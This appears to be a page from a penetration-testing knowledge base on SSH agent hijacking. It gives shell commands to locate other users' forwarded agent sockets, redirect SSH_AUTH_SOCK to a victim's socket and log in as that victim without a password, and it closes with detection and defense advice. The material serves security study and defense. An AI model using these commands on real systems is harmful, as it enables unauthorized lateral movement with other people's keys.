# SSH Agent Hijacking

**When a user forwards their SSH agent (`ssh -A`) onto a host, any process that can reach the agent's socket — including you, if you are root or share the user's context — can authenticate as that user to anywhere their key is trusted.** The agent holds decrypted private keys in memory and answers signing requests over a Unix socket named in `SSH_AUTH_SOCK`. Hijacking it does not recover the key, but it lets you *use* the key silently, pivoting laterally (and often to more privileged hosts) without a password. It is a lateral-movement/privilege-escalation staple on jump hosts.

## Find live agent sockets

```bash
# your own agent
echo "$SSH_AUTH_SOCK"; ssh-add -l

# other users' forwarded agents (readable if you are root or share the group)
ls -la /tmp/ssh-*/agent.* 2>/dev/null
find /tmp -type s -name 'agent.*' 2>/dev/null
```

## Hijack an agent

Point `SSH_AUTH_SOCK` at another user's agent socket, then use their loaded keys:

```bash
export SSH_AUTH_SOCK=/tmp/ssh-XXXX/agent.1234
ssh-add -l                       # lists the victim's loaded keys
ssh victim@internal-host         # authenticate AS the victim, no password
```

As root you can read any agent socket; as a peer you need read/write on the socket (group-accessible forwarded agents on shared jump hosts are the classic exposure).

## Related lateral primitives

- **Recovered private keys** on disk are the on-disk equivalent — see [SSH Keys and Configuration](Password-Mining/SSH-Keys-and-Configuration.md).
- Agent hijacking pairs with [pspy unprivileged Linux process snooping](pspy-unprivileged-Linux-process-snooping.md) to spot when a privileged user connects with agent forwarding.

## Detection and defenses

- **Detection:** `SSH_AUTH_SOCK` reuse across users, multiple processes accessing one agent socket, unexpected outbound SSH from a jump host.
- **Defenses:** avoid `ssh -A`/`ForwardAgent yes` on untrusted hosts (use `ProxyJump`/`ssh -J` instead); confine agents with `ssh-add -c`/`-t`; keep agent sockets owner-only.

## Related
- [Linux Privilege Escalation](README.md) — module MOC
- [SSH Keys and Configuration](Password-Mining/SSH-Keys-and-Configuration.md) — recovering private keys from disk
- [pspy unprivileged Linux process snooping](pspy-unprivileged-Linux-process-snooping.md) — catch privileged users forwarding agents
- [Password Mining](Password-Mining/Password-Mining.md) — the broader credential-discovery context
